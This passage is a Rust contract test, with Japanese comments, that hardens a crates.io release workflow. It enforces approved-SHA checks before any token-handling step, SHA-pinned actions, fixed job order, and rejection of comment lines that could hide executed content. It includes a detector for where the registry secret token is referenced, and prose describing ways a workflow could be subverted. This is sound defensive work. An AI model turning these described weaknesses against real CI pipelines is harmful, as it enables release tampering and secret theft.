//! イシュー #3922 作業 4「承認 SHA の固定」（`release.yml` の `expected_sha` 入力）の
//! 配線を fail-closed に固定する契約テスト。
//!
//! `workflow_dispatch` はブランチ先端を解決するため、人が SHA を確認した後に
//! ブランチが進むと未承認コミットが公開され得る。これを防ぐ検証ステップが
//! (1) 入力として宣言され、(2) package / build / verify / publish の各ジョブの先頭にあり、
//! (3) トークンを扱うどのステップ（認証 action・`steps.auth.outputs`・`CARGO_REGISTRY_TOKEN` の参照）よりも前に置かれ、
//! (4) 空値・不一致の検査と失敗経路（`exit 1` 3 個以上）を持ち、
//! (5) `if:` / `continue-on-error` で無効化できず、
//! (6) 入力値を `run:` へ直接展開せず `env:` 経由で受け取ることを確認する。
//! 加えて publish ジョブの `needs: [package, build, verify]` 維持・`continue-on-error` 不在・
//! Checkout ステップ内の `ref: ${{ github.sha }}` を固定する。
//!
//! イシュー #3943（codex round 7・round 8 の P1）: ジョブは `package` → `build` → `verify` → `publish` の 4 つで、
//! ジョブ集合と並びを固定する。package はビルドコードを実行しない（cargo の行は `--no-verify` の `cargo package`
//! 1 行だけ）ジョブで公開物のダイジェストを確定し、ジョブ出力の書き手になる。build は package の値と照合した
//! .crate そのものを展開・読み取り専用化し、直後にそのパッケージを検証ビルドする（ビルドコードを実行するのは
//! 最後のステップだけ）。verify は package の値を使わず（`needs` なし）、guard 群・`cargo package --list`・
//! dry-run を行う（ビルドコードを実行するのは最後の dry-run だけ）。build を verify から分けたのは round 8 の P1:
//! ビルドコードが同じジョブの checkout・Cargo の設定を書き換えて、後続の `--list` と dry-run を欺けるため。
//! build・verify はジョブ出力を持たない。publish は build・verify の両方の成功を前提にし、package の値と認証前に
//! 照合し、公開の直後に sparse index の `cksum` と事後照合する（`cargo publish` は作成済みの
//! .crate を受け取れず、送るバイト列を公開前に照合できないため。取り消しはできず、検知だけ）。公開と事後照合は
//! 最後の 1 つのステップにまとめ、`cargo publish` の終了コードを保持して必ず照合する（codex round 10 の P1:
//! アップロード後の通信エラーで公開のステップが失敗すると、別のステップの照合は既定でスキップされる）
//! （`check_digest_binding`・`check_build_job`・`check_verify_build_code`・`check_published_digest`・
//! `check_package_cargo_commands`）。package・build も verify と同じ水準（ヘッダ・ステップ名・各ステップ本体の
//! 全文、直接の `uses:` の SHA 固定）で固定する。
//! codex round 12 の P1: 公開を始めた後でジョブの上限（`timeout-minutes`）に達すると事後照合へ進めないため、
//! `cargo publish` を coreutils の timeout で制限し、公開より前のステップにも個別の上限を付ける。前段の上限の
//! 合計・公開の上限と KILL までの猶予・事後照合の最悪・余裕の合計がジョブの上限以下であることを
//! `check_publish_time_budget` が release.yml から値を読み取って確かめる。timeout の有無は curl・jq と同じく、
//! 認証より前の照合ステップと公開のステップの先頭で確かめる（`check_publish_postcheck_tools_precheck`）。
//! codex round 13 の P0: 全文固定の照合は `strip_comments` で `#` 行を除いた本文を比べるが、`run: |` 等の
//! ブロックスカラーの中の `#` 行は YAML 上はスクリプトの一部で、GitHub Actions はその中の式も展開する
//! （ヒアドキュメント等ではシェルにとってもデータになる）。除いた行に実行内容を隠せないよう、
//! `check_no_comment_lines_in_block_scalars` が release.yml 全体で、ブロックスカラーの中の `#` 行と、
//! `${{` を含む `#` 行（YAML コメントを含む）を拒否する。これで、全文固定の照合が除く `#` 行は、
//! 実行内容に入らない YAML コメントだけになる（`check_pinned_text` の先頭で検査する）。
//! 同じ行（承認 SHA 検証・Checkout・Setup 等）が複数のジョブにあるため、変異テストは
//! `replace_in_job` でジョブを明示して変える（「ファイル内の最初の 1 箇所」は package を指す）。
//!
//! イシュー #3925: `CARGO_REGISTRY_TOKEN` を扱う publish ジョブは、可変参照
//! （`@latest`・ブランチ・タグ）のコードを同一ジョブで実行してはならない
//! （`GITHUB_PATH` / `GITHUB_ENV` 経由で後続の `cargo` を差し替えられるため）。
//! publish ジョブの全 `uses:` が 40 桁の小文字 16 進 SHA 固定であることを固定する。
//! verify ジョブはトークンを受け取らないため対象外（`Fandhe-AI/actions@latest` を許容）。
//! 検査範囲は publish の直接の `uses:` の SHA 固定と、トークンを取り得る `secrets` 参照を
//! publish ジョブ内に限ること。`run:` 内のコード（`curl` 等）・`container` / `services`・
//! SHA 固定 action の内部の可変参照は対象外（検査・禁止は追加しない）。
//!
//! ジョブの範囲は `jobs_block`（`jobs:` の範囲）と `job_range`（その中のジョブの範囲）が一律に
//! 決める（`jobs()` の package / build / verify / publish、`check_publish_pinned_uses`、
//! `check_token_secret_only_in_publish`）。見出しは `jobs:` の範囲内だけで数え、範囲は見出しから
//! 次のジョブ見出しか `jobs:` の終わりまでとする。verify と publish の間や publish の後ろの
//! ジョブのキー・`uses:` は verify / publish の検査に混ざらず、`jobs:` の外の同名キーも見出しに
//! ならない。本ファイルが検証するのは**この範囲の決め方だけ**で、実際の release.yml へ足す
//! ジョブが許されるかは別問題である。`workflow_release_version_single_line_contract.rs`（#3926）が
//! release.yml 全体で `continue-on-error`・状態関数・追加の `needs`・追加の `inputs` /
//! `RELEASE_VERSION` 行などを禁じるため、ジョブを足すにはその契約にも適合する（または一緒に
//! 見直す）必要がある。`jobs:` の外側を含む publish 以外の `secrets` /
//! `CARGO_REGISTRY_TOKEN` の参照は拒否する。範囲が曖昧になる書き方（`jobs:` の欠落・重複、
//! 見出しの欠落・重複・不正、許可リスト外の終端の行、ジョブ途中のインデント 2 以下のコメント）は
//! Err にする。限界: 判定は行ベースで、YAML 仕様に反する字下げの複数行引用符スカラー等の内部に
//! 見出し行そのもの（`  later:`）を偽装する書き方は検知の対象外（詳細は `job_range`）。
//!
//! スクリプト展開（イシュー #3943）: release.yml の `run:` は、承認 SHA の検証ステップ（checkout より前に走るため
//! 直書きのまま）を除いて `bash tools/ci/<name>.sh [固定の引数]` の固定の 1 行で、処理の本体は `tools/ci/` の
//! スクリプトにある（独自ロジックを YAML に書かない規約、`.claude/rules/ci.md`）。本ファイルの既存の検査（ステップ全文・
//! cargo の行・トークン・時間の予算・変異テスト）は、実ファイルのスクリプトを `run: |` の本文へ戻した展開済みの
//! release.yml（`read_release_workflow`、定義は `support/release_scripts.rs`）に対して行い、生の release.yml
//! （`read_raw_release_workflow`）には「`run:` の固定 1 行化」「スクリプトの形・使用の 1 対 1」「ビルドコードを実行する
//! ステップより後に tools/ci のスクリプトを呼ぶステップが無い（信頼の不変条件）」「git のモード・シンボリックリンク・
//! ルート確認」を検査する。スクリプトの実ファイルそのものの実行は、publish（全ケース）・パッケージのダイジェスト
//! （偽 cargo）・入力バージョンの形式検証の各テストが行う。
//!
//! 「ガードの中身を消しても通る」形骸化を防ぐため、実ファイルへ変異を加えた文字列を
//! 同じ検査関数へ渡し、FAIL することを `mutation_*` テストで確認する。
//!
//! 外部 YAML パーサは使わない（REQ-3・xtask 外部依存ゼロ方針）ため、
//! `workflow_shared_target_contract.rs` と同じく行ベースの文字列一致に留める。

use std::path::{Path, PathBuf};

#[path = "support/release_scripts.rs"]
mod release_scripts;

const GUARD_STEP_NAME: &str = "guard: 承認 SHA（expected_sha）の検証";

/// publish ジョブの認証ステップ（Trusted Publishing、`id: auth`）の `name:` 行。
/// 変異テストが「トークン取得ステップの直前」を指す位置として使う。
const AUTH_STEP_NAME_LINE: &str = "      - name: \"auth: crates.io Trusted Publishing\"\n";

/// 認証 action（短期トークンを取得する `rust-lang/crates-io-auth-action`）の `uses:` の名前部分。
const AUTH_ACTION: &str = "rust-lang/crates-io-auth-action";

/// 認証ステップの出力（短期トークン）の参照式。`CARGO_REGISTRY_TOKEN` の綴りを経由せずに
/// トークンを他のステップへ渡せるため、トークンを扱うステップの判定に含める。
const AUTH_TOKEN_OUTPUT: &str = "steps.auth.outputs";

/// package ジョブの `outputs.crate_sha256` が参照する式（`${{ }}` の中身。イシュー #3943）。
const DIGEST_OUTPUT_EXPR: &str = " steps.digest.outputs.crate_sha256 ";

/// ステップ（または任意の断片）がトークンを扱うか。`CARGO_REGISTRY_TOKEN` の参照、認証 action の
/// 呼び出し、認証ステップの出力参照のいずれか。空白を除いて照合し、`steps . auth` 等の
/// 綴りの崩しも拾う。
fn handles_token(text: &str) -> bool {
    let squeezed: String = text.chars().filter(|c| !c.is_whitespace()).collect();
    squeezed.contains("CARGO_REGISTRY_TOKEN")
        || squeezed.contains(AUTH_ACTION)
        || squeezed.contains(AUTH_TOKEN_OUTPUT)
}

/// スクリプト展開済みの release.yml（実ファイルの `run: bash tools/ci/...` を、`tools/ci/` の実ファイルから
/// `run: |` の本文へ展開したもの。展開の定義は `support/release_scripts.rs`）。ステップ全文の固定・cargo の行・
/// トークンの扱い・時間の予算などの既存の検査は、この展開済みの本文に対して行う。
fn read_release_workflow() -> String {
    release_scripts::read_expanded_workflow()
}

/// 生の release.yml（展開しない。`run:` が固定の 1 行であることの検査に使う）。
fn read_raw_release_workflow() -> String {
    release_scripts::read_raw_workflow()
}

/// 行頭の空白の桁数（YAML の字下げ。タブは数えない）。
fn indent_width(l: &str) -> usize {
    l.len() - l.trim_start_matches(' ').len()
}

/// ブロックスカラーを始める行（`key: |`・`- key: >-`・`"a:b": |2 # 説明`・`run: !!str |`・`- |` 等）なら、内容の
/// 字下げの基準になる桁（`- ` で始まる行はその後ろの桁、それ以外は行の字下げ）を返す。行末（末尾のコメントを
/// 除く）の語がブロック指示子（`|` / `>` の後ろに chomping・字下げ指示子だけ）であれば、前の部分（キー・タグ・
/// アンカー等）の形は問わずブロックの開始とみなす（認識できない書き方でブロックを見落とさないよう、広く取る）。
fn block_scalar_key_column(l: &str) -> Option<usize> {
    if l.trim_start().starts_with('#') {
        return None;
    }
    let body = match l.split_once(" #") {
        Some((b, _)) => b,
        None => l,
    }
    .trim_end();
    let last = body.rsplit(' ').next()?;
    let mut chars = last.chars();
    if !matches!(chars.next(), Some('|' | '>'))
        || !chars.all(|c| matches!(c, '-' | '+' | '1'..='9'))
    {
        return None;
    }
    let indent = indent_width(l);
    // 末尾コメントを除いた `body` から判定する（生の行 `l` を使うと `- | # x` の `#` 以降を値の一部と誤る）。
    let rest = &body[indent..];
    match rest.strip_prefix('-') {
        Some(r) if r.starts_with(' ') => {
            // `-` の後ろがタグ（`!`）・アンカー（`&`）・ブロック指示子だけなら、シーケンス項目そのものが
            // ブロックスカラーで、基準は `-` の桁（浅い側）。それ以外は `- key: |` のキーの桁。
            let only_indicators = r
                .split_whitespace()
                .all(|t| t == last || t.starts_with('!') || t.starts_with('&'));
            if only_indicators {
                Some(indent)
            } else {
                Some(indent + 1 + (r.len() - r.trim_start_matches(' ').len()))
            }
        }
        _ => Some(indent),
    }
}

/// release.yml の生テキストで、全文固定の照合（`strip_comments` 後の比較）が除く `#` 行に実行内容を
/// 隠せないことを確かめる（codex round 13 の P0）。次のいずれかがあれば Err:
/// (1) ブロックスカラー（`run: |` 等）の中の `#` 行。キーより深い字下げの行はブロックの内容とみなす
/// （明示の字下げ指示子で内容が始まる桁より浅い行も含め、内容側へ倒す）。
/// (2) ブロックの途中に置いた、キー以下の字下げの `#` 行の後ろへ、再びキーより深い内容の行が続く形
/// （YAML として曖昧なため、どちらに解釈されても拒否する）。
/// (3) 改行以外の制御文字（タブ・単独の `\r` 等）と、ASCII のスペース以外の空白類（NBSP 等）。行の分け方と
/// `#` 行の判定（`trim_start`）が YAML と食い違い、YAML では内容の行を `#` 行として除かせ得る。
/// (4) `${{` を含む `#` 行（YAML コメントを含む。複数行の引用符スカラーの中など、行ベースでは
/// コメントか値か決められない位置でも、式の展開を持ち込めないようにする）。
/// 外部 YAML パーサは使わないため行ベースの判定で、YAML の解釈が分かれる形は拒否側へ倒す。
fn check_no_comment_lines_in_block_scalars(contents: &str) -> Result<(), String> {
    // 行の分け方を `strip_comments`（`str::lines`。`\n` と `\r\n` だけで分ける）と YAML でそろえる。YAML は単独の
    // `\r` や Unicode の改行も行の区切りに使い得るため、改行以外の制御文字と、ASCII のスペース以外の空白類
    // （NBSP・全角スペース・`\u{2028}` 等。`trim_start` は落とすが YAML の字下げにはならない）を全体で拒否する
    // （security-auditor の M1・M2）。
    for (i, l) in contents.split('\n').enumerate() {
        if let Some(c) = l
            .chars()
            .find(|c| c.is_control() || (c.is_whitespace() && *c != ' '))
        {
            return Err(format!(
                "{} 行目: 改行以外の制御文字か、ASCII のスペース以外の空白類（U+{:04X}）がある（行の分け方・字下げが YAML と食い違う）",
                i + 1,
                c as u32
            ));
        }
    }
    let lines: Vec<&str> = contents.lines().collect();
    let is_comment = |l: &str| l.trim_start().starts_with('#');
    for (i, l) in lines.iter().enumerate() {
        if is_comment(l) && l.contains("${{") {
            return Err(format!(
                "{} 行目: `#` 行に `${{{{` がある（コメントの中でも式は展開され得る）: {l}",
                i + 1
            ));
        }
    }
    let mut block: Option<(usize, usize)> = None; // (キーの桁, 開始行)
    for (i, l) in lines.iter().enumerate() {
        if let Some((key_col, start)) = block {
            if l.trim().is_empty() {
                continue;
            }
            if indent_width(l) > key_col {
                if is_comment(l) {
                    return Err(format!(
                        "{} 行目: {} 行目から始まるブロックスカラー（`run: |` 等）の中に `#` 行がある（全文固定の照合が除くため、実行内容を隠せる）: {l}",
                        i + 1,
                        start + 1
                    ));
                }
                continue;
            }
            if is_comment(l) {
                let next = lines[i + 1..]
                    .iter()
                    .find(|n| !n.trim().is_empty() && !is_comment(n));
                if next.is_some_and(|n| indent_width(n) > key_col) {
                    return Err(format!(
                        "{} 行目: {} 行目から始まるブロックスカラーの途中に、キー以下の字下げの `#` 行がある（YAML の解釈が分かれる）: {l}",
                        i + 1,
                        start + 1
                    ));
                }
            }
            block = None;
        }
        if !is_comment(l) {
            if let Some(col) = block_scalar_key_column(l) {
                block = Some((col, i));
            }
        }
    }
    Ok(())
}

/// コメント行を除去した本文を返す。
fn strip_comments(s: &str) -> String {
    s.lines()
        .filter(|l| !l.trim_start().starts_with('#'))
        .collect::<Vec<_>>()
        .join("\n")
}

/// release.yml のジョブの並び（イシュー #3943。ジョブ集合は固定）。package はビルドコードを実行せずに
/// 公開物のダイジェストを確定し、build はその値と照合したパッケージを展開して検証ビルドし、
/// verify は guard 群・`cargo package --list`・dry-run を行い、publish は同じ値と認証前に照合してから
/// 公開し、公開後に sparse index の cksum と事後照合する。build を verify から分けたのは codex round 8 の
/// P1（ビルドコードが同じジョブの checkout・Cargo の設定を書き換えて後続の `--list`・dry-run を欺ける）。
const JOB_ORDER: [&str; 4] = ["package", "build", "verify", "publish"];

/// `jobs()` が返す 4 ジョブの本文（コメント除去後）。どれも `String` のため、タプルではなく名前付きの
/// フィールドで受け取り、取り違えをコンパイル時に防ぐ。
#[derive(Debug)]
struct Jobs {
    package: String,
    build: String,
    verify: String,
    publish: String,
}

/// `jobs:` 直下の `package` / `build` / `verify` / `publish` ジョブ本文をコメント除去後に返す。
///
/// いずれも `job_range` が決める範囲（自身の見出しから次のジョブ見出しの直前まで）で、
/// 間・後ろのジョブを含めない。`JOB_ORDER` の順に並ぶことは明示的に確認する。範囲が重ならない
/// ことは、`job_range` が次の見出しで終わることから従う（順序が正しければ前のジョブの終端は
/// 次のジョブの見出し以前）。本文は先頭に `\n` を含み、`\n    steps:` の検索と整合する。
fn jobs(contents: &str) -> Result<Jobs, String> {
    let body = strip_comments(contents);
    let mut ranges = Vec::new();
    for name in JOB_ORDER {
        ranges.push(job_range(&body, name)?);
    }
    if !ranges.windows(2).all(|w| w[0].0 < w[1].0) {
        return Err("ジョブは package → build → verify → publish の順にある必要がある".into());
    }
    let text = |i: usize| body[ranges[i].0 - 1..ranges[i].1].to_string();
    Ok(Jobs {
        package: text(0),
        build: text(1),
        verify: text(2),
        publish: text(3),
    })
}

/// `key: value` 形式の行を `(key, value)` に分解する（キーは英数字・`_`・`-` のみ）。
fn split_kv(s: &str) -> Option<(String, String)> {
    let (raw, v) = s.split_once(':')?;
    let raw = raw.trim();
    // 引用符付きキー（`"if":` / `'continue-on-error':`）は引用符を外して正規化する。
    let k = ["\"", "'"]
        .iter()
        .find_map(|q| raw.strip_prefix(q).and_then(|r| r.strip_suffix(q)))
        .unwrap_or(raw);
    if k.is_empty() {
        return None;
    }
    if !k
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
    {
        // 解釈できないキー表記は握りつぶさず、呼び出し側が拒否できる印を返す。
        return Some((UNPARSABLE_KEY.to_string(), v.trim().to_string()));
    }
    Some((k.to_string(), v.trim().to_string()))
}

/// `split_kv` が解釈できなかったキー表記の印（検査側で拒否する）。
const UNPARSABLE_KEY: &str = "<unparsable>";

/// ステップ直下のキーだけを順序に依存せず列挙する。先頭行（`      - key:`）と
/// インデント 8 の行が対象で、`run: |` のブロック本文や `env:` / `with:` の入れ子
/// （インデント 10 以上）は含めない。
fn step_keys(step: &str) -> Vec<(String, String)> {
    step.lines()
        .filter_map(|l| {
            if let Some(r) = l.strip_prefix("      - ") {
                key_line(r)
            } else if l.starts_with("        ") && !l.starts_with("         ") {
                key_line(l.trim_start())
            } else {
                None
            }
        })
        .collect()
}

/// ジョブ直下（インデント 4）のキーを列挙する。`steps:` 以降は呼び出し側が除外する。
fn job_keys(header: &str) -> Vec<(String, String)> {
    header
        .lines()
        .filter(|l| l.starts_with("    ") && !l.starts_with("     "))
        .filter_map(|l| key_line(l.trim_start()))
        .collect()
}

/// キー位置の行を分解する。`key: value` でなければ（`? key` 等の複合キー表記）
/// 握りつぶさず解釈不能として返し、検査側で拒否させる。
fn key_line(s: &str) -> Option<(String, String)> {
    split_kv(s).or_else(|| Some((UNPARSABLE_KEY.to_string(), s.to_string())))
}

/// ステップ直下のキー `parent:` の入れ子（インデント 10）にある `child` の値を返す。
fn nested_value(step: &str, parent: &str, child: &str) -> Option<String> {
    let mut inside = false;
    for l in step.lines() {
        if l.starts_with("        ") && !l.starts_with("         ") {
            inside = split_kv(l.trim_start()).is_some_and(|(k, _)| k == parent);
        } else if inside && l.starts_with("          ") && !l.starts_with("           ") {
            if let Some((k, v)) = split_kv(l.trim_start()) {
                if k == child {
                    return Some(v);
                }
            }
        }
    }
    None
}

/// guard の `run:` 本文（ブロックスカラーのインデント 10 を除去）を取り出す。
fn guard_script(step: &str) -> Result<String, String> {
    let mut lines = step.lines();
    // ステップ直下（インデント 8 ちょうど）の `run: |` 行だけを起点にする。
    lines
        .by_ref()
        .find(|l| *l == "        run: |")
        .ok_or("guard に `run: |` が無い")?;
    Ok(lines
        .take_while(|l| l.is_empty() || l.starts_with("          "))
        .map(|l| l.strip_prefix("          ").unwrap_or(l))
        .collect::<Vec<_>>()
        .join("\n"))
}

/// guard の `run:` 本文を実際に bash で実行し、終了コードを返す。
/// 環境は `PATH` と guard が読む 3 変数のみ（`env_clear()`）。bash を起動できなければ失敗。
fn run_guard(script: &str, mode: &str, expected: &str, run_sha: &str) -> Result<i32, String> {
    let status = std::process::Command::new("bash")
        .arg("-c")
        .arg(script)
        .env_clear()
        .env("PATH", std::env::var("PATH").unwrap_or_default())
        .env("RELEASE_MODE", mode)
        .env("RELEASE_EXPECTED_SHA", expected)
        .env("RELEASE_RUN_SHA", run_sha)
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map_err(|e| format!("bash を起動できない（スキップせず失敗とする）: {e}"))?;
    status
        .code()
        .ok_or_else(|| "bash がシグナルで終了した".to_string())
}

/// guard の挙動を 8 ケースで検証する（成功 = 0、失敗 = 非 0）。
fn check_guard_behavior(name: &str, script: &str) -> Result<(), String> {
    let run_sha = "a".repeat(40);
    let other = "b".repeat(40);
    let upper = run_sha.to_uppercase();
    let cases: [(&str, &str, &str, bool, &str); 9] = [
        ("publish", "", &run_sha, false, "publish + 空欄"),
        ("publish", "xyz", &run_sha, false, "publish + 形式不正"),
        ("publish", &upper, &run_sha, false, "publish + 大文字"),
        ("publish", &other, &run_sha, false, "publish + 不一致"),
        ("publish", &run_sha, &run_sha, true, "publish + 一致"),
        ("dry-run-only", "", &run_sha, true, "dry-run + 空欄"),
        ("dry-run-only", &run_sha, &run_sha, true, "dry-run + 一致"),
        ("dry-run-only", &other, &run_sha, false, "dry-run + 不一致"),
        ("dry-run-only", "xyz", &run_sha, false, "dry-run + 形式不正"),
    ];
    for (mode, expected, sha, ok, label) in cases {
        let code = run_guard(script, mode, expected, sha)?;
        if (code == 0) != ok {
            return Err(format!(
                "`{name}` の guard 実行結果が想定と異なる: {label}（exit={code}、期待は{}）",
                if ok { "成功" } else { "失敗" }
            ));
        }
    }
    Ok(())
}

fn check_input(contents: &str) -> Result<(), String> {
    let body = strip_comments(contents);
    // 入力の見出し行は行全体の完全一致で探す（部分一致で別の位置を拾わない）。
    let at = body
        .lines()
        .scan(0usize, |off, l| {
            let here = *off;
            *off += l.len() + 1;
            Some((here, l))
        })
        .find(|(_, l)| *l == "      expected_sha:")
        .map(|(o, _)| o)
        .ok_or("workflow_dispatch に expected_sha 入力が無い")?;
    // `expected_sha:` 直下（インデント 8）のキーだけを取り出す（description 内の文字列では通さない）。
    let keys: Vec<(String, String)> = body[at..]
        .lines()
        .skip(1)
        .take_while(|l| l.starts_with("        ") || l.trim().is_empty())
        .filter(|l| l.starts_with("        ") && !l.starts_with("         "))
        .filter_map(|l| key_line(l.trim_start()))
        .collect();
    if keys.iter().any(|(k, _)| k == UNPARSABLE_KEY) {
        return Err("expected_sha 入力に解釈できないキー表記がある".into());
    }
    for (key, want) in [
        ("type", "string"),
        ("required", "false"),
        ("default", "\"\""),
    ] {
        let got = keys.iter().find(|(k, _)| k == key).map(|(_, v)| v.as_str());
        if got != Some(want) {
            return Err(format!(
                "expected_sha 入力の `{key}` が `{want}` でない（実際: {got:?}）"
            ));
        }
    }
    Ok(())
}

/// ステップ先頭行（インデント 6 の `- ` の後）の正規形か。`- ` の直後が空白以外で、
/// 続く部分がプレーンな `key: value`（`split_kv` が解釈できるキー）であること。
/// 空白 2 つ以上・`-` 単独行・タブ・アンカー（`&`）・タグ（`!`）・flow mapping（`{`）等は
/// `step_keys` がインデント 8 のキーを読む前提を崩す（`uses` / `if` / `continue-on-error`
/// を隠せる）ため、許可リスト（この正規形のみ）による反転判定で違反に倒す。
fn is_canonical_step_start(line: &str) -> bool {
    let Some(rest) = line.strip_prefix("      - ") else {
        return false;
    };
    if rest.starts_with(char::is_whitespace) {
        return false;
    }
    split_kv(rest).is_some_and(|(k, _)| k != UNPARSABLE_KEY)
}

/// ジョブ本文の `steps:` 以降をステップ単位（`      - ` 始まり）に分割する。
///
/// インデントを動的に追わず、`steps:` 配下の非空行を次の 3 形に限る（fail-closed）:
/// ステップ先頭行（正規形、`is_canonical_step_start`）・インデント 8 以上の続き行・
/// `steps:` を終える（インデントが 0・2・4 のいずれか）行。ブロックスカラー（`run: |`）の
/// 本文は常にインデント 9 以上のため誤検知しない。インデント 6（正規形以外）・7・
/// 1〜5 のずれ・タブ始まりの行は、キーを行ベースの読み取りから隠せるため拒否する。
fn split_steps(job: &str) -> Result<Vec<String>, String> {
    let at = job.find("\n    steps:\n").ok_or("steps が無い")? + "\n    steps:\n".len();
    let mut steps: Vec<String> = Vec::new();
    for l in job[at..].lines() {
        if l.trim().is_empty() {
            continue;
        }
        let indent = l.len() - l.trim_start_matches(' ').len();
        if l[indent..].starts_with('\t') {
            return Err(format!("`steps:` 配下にタブ始まりの行がある: {l:?}"));
        }
        // `steps:` を終える行（ジョブ直下のキー等）。ずれたインデントは終端とみなさず拒否する。
        if indent < 6 {
            if matches!(indent, 0 | 2 | 4) {
                break;
            }
            return Err(format!("`steps:` 直下のインデントが不正な行がある: {l}"));
        }
        match indent {
            6 => {
                if !is_canonical_step_start(l) {
                    return Err(format!(
                        "ステップ先頭行が正規形（`      - key: value`）でない: {l:?}"
                    ));
                }
                steps.push(String::new());
            }
            7 => return Err(format!("`steps:` 配下にインデント 7 の行がある: {l}")),
            _ => {
                if steps.is_empty() {
                    // 最初のステップより前に項目外の行があれば捨てずに拒否する。
                    return Err(format!(
                        "`steps:` 直下の最初のステップより前に解釈できない行がある: {l}"
                    ));
                }
            }
        }
        if let Some(cur) = steps.last_mut() {
            cur.push_str(l);
            cur.push('\n');
        }
    }
    Ok(steps)
}

/// ステップ本文（`steps:` 配下）を取り除いた、ワークフロー直下・ジョブ直下の行だけを返す。
fn outside_steps(body: &str) -> String {
    let mut out = Vec::new();
    let mut in_steps = false;
    for l in body.lines() {
        if in_steps {
            if l.trim().is_empty() || l.starts_with("      ") {
                continue;
            }
            in_steps = false;
        }
        if l == "    steps:" {
            in_steps = true;
            continue;
        }
        out.push(l);
    }
    out.join("\n")
}

/// トークンはステップ内（`env`）にだけ置く。ワークフロー直下・ジョブ直下（`steps:` の前後）
/// の `env` 等に `CARGO_REGISTRY_TOKEN` があると、guard 失敗後も全ステップへ供給され得る。
fn check_token_only_in_steps(contents: &str) -> Result<(), String> {
    let outside = outside_steps(&strip_comments(contents));
    if handles_token(&outside) {
        return Err("`CARGO_REGISTRY_TOKEN` がワークフロー直下またはジョブ直下にある".into());
    }
    Ok(())
}

/// ジョブ直下（インデント 4、`steps:` の前後とも）のキーに `continue-on-error` や
/// 解釈できない表記が無いこと。
fn check_job_level_keys(name: &str, job: &str) -> Result<(), String> {
    for l in outside_steps(job).lines() {
        if l.starts_with("    ") && !l.starts_with("     ") {
            if let Some((k, _)) = key_line(l.trim_start()) {
                if k == "continue-on-error" || k == UNPARSABLE_KEY {
                    return Err(format!("`{name}` のジョブ直下に `{k}` がある: {l}"));
                }
            }
        }
    }
    Ok(())
}

/// ジョブの Checkout ステップ（直下 `uses` が `actions/checkout@` 始まり）を返す。
fn find_checkout(job: &str) -> Result<String, String> {
    let mut found: Vec<String> = split_steps(job)?
        .into_iter()
        .filter(|st| {
            step_keys(st)
                .iter()
                .any(|(k, v)| k == "uses" && v.starts_with("actions/checkout@"))
        })
        .collect();
    match found.len() {
        1 => Ok(found.remove(0)),
        n => Err(format!("Checkout ステップがちょうど 1 件でない（{n} 件）")),
    }
}

/// Checkout の `with` 直下のキー名を列挙する（引用符は正規化、解釈不能は印付き）。
fn with_keys(step: &str) -> Vec<String> {
    let mut inside = false;
    let mut keys = Vec::new();
    for l in step.lines() {
        if l.starts_with("        ") && !l.starts_with("         ") {
            inside = key_line(l.trim_start()).is_some_and(|(k, _)| k == "with");
        } else if inside && l.starts_with("          ") && !l.starts_with("           ") {
            if let Some((k, _)) = key_line(l.trim_start()) {
                keys.push(k);
            }
        }
    }
    keys
}

/// Checkout の取得元・ref を差し替えられないこと。`ref` は `ref_allowed` の場合のみ許容
/// （publish の `ref` は `github.sha` との完全一致を別途検証する）。`repository` は常に不可。
fn check_checkout_with(name: &str, job: &str, ref_allowed: bool) -> Result<(), String> {
    let checkout = find_checkout(job).map_err(|e| format!("`{name}`: {e}"))?;
    for k in with_keys(&checkout) {
        if k == "repository" || k == UNPARSABLE_KEY || (k == "ref" && !ref_allowed) {
            return Err(format!("`{name}` の Checkout の `with` が `{k}` を持つ"));
        }
    }
    Ok(())
}

/// トークン参照ステップ以前のステップ直下に許容する `if` の値（反転判定の許可リスト）。
/// 現行 `release.yml` には該当ステップに `if` が無いため空。`if` を足す場合はここへ
/// 完全一致の値を追加し、guard 失敗後にトークン注入ステップが起動しないことを再確認する。
const ALLOWED_STEP_IF_UP_TO_TOKEN: &[&str] = &[];

/// 各ジョブの先頭ステップ（guard）から `CARGO_REGISTRY_TOKEN` 参照ステップまでの全ステップは、
/// ステップ直下の `if` が「無い」か「許可リストと完全一致」で、`continue-on-error` を持たない
/// こと（拒否リストではなく反転判定。`!success()` 等の未知の表記は自動的に拒否される）。
fn check_steps_up_to_token(name: &str, job: &str) -> Result<(), String> {
    let steps = split_steps(job)?;
    let Some(last) = steps.iter().rposition(|s| handles_token(s)) else {
        return Ok(());
    };
    for (i, step) in steps[..=last].iter().enumerate() {
        for (key, value) in step_keys(step) {
            let ok = match key.as_str() {
                "if" => ALLOWED_STEP_IF_UP_TO_TOKEN.contains(&value.as_str()),
                "continue-on-error" => false,
                k => k != UNPARSABLE_KEY,
            };
            if !ok {
                return Err(format!(
                    "`{name}` の {} 番目のステップ（トークン参照ステップ以前）が `{key}: {value}` を持つ",
                    i + 1
                ));
            }
        }
    }
    Ok(())
}

fn check_job(name: &str, job: &str) -> Result<(), String> {
    // guard は `steps:` 直下の最初のリスト項目であること（無名の `- run:` / `- uses:` 先行も拒否）。
    // 先頭ステップなので、トークン注入や checkout より前に実行される。
    let steps = split_steps(job).map_err(|e| format!("`{name}`: {e}"))?;
    let step = steps
        .first()
        .ok_or(format!("`{name}` ジョブにステップが無い"))?;
    // guard ステップ全体（env・run を含む）にトークン参照が無いこと。
    if handles_token(step) {
        return Err(format!(
            "`{name}` の検証ステップが `CARGO_REGISTRY_TOKEN` を参照している"
        ));
    }
    let name_value = step_keys(step)
        .into_iter()
        .find(|(k, _)| k == "name")
        .map(|(_, v)| v);
    if name_value.as_deref() != Some(&format!("\"{GUARD_STEP_NAME}\"")) {
        return Err(format!(
            "`{name}` の `steps:` 直下の最初の項目は SHA 検証でなければならない"
        ));
    }
    // run 本文（スクリプト内容）に限った断片照合。YAML の構造判定ではなく、
    // 実行結果は下の `check_guard_behavior` が別途確認する。
    let script = guard_script(step)?;
    for required in [
        "set -euo pipefail",
        "[0-9a-f]{40}",
        "-z \"${RELEASE_EXPECTED_SHA}\"",
        "!= \"${RELEASE_RUN_SHA}\"",
    ] {
        if !script.contains(required) {
            return Err(format!("`{name}` の検証ステップに `{required}` が無い"));
        }
    }
    let run_value = step_keys(step)
        .into_iter()
        .find(|(k, _)| k == "run")
        .map(|(_, v)| v);
    if run_value.as_deref() != Some("|") {
        return Err(format!("`{name}` の検証ステップの `run` がブロックでない"));
    }
    let run_body = script.as_str();
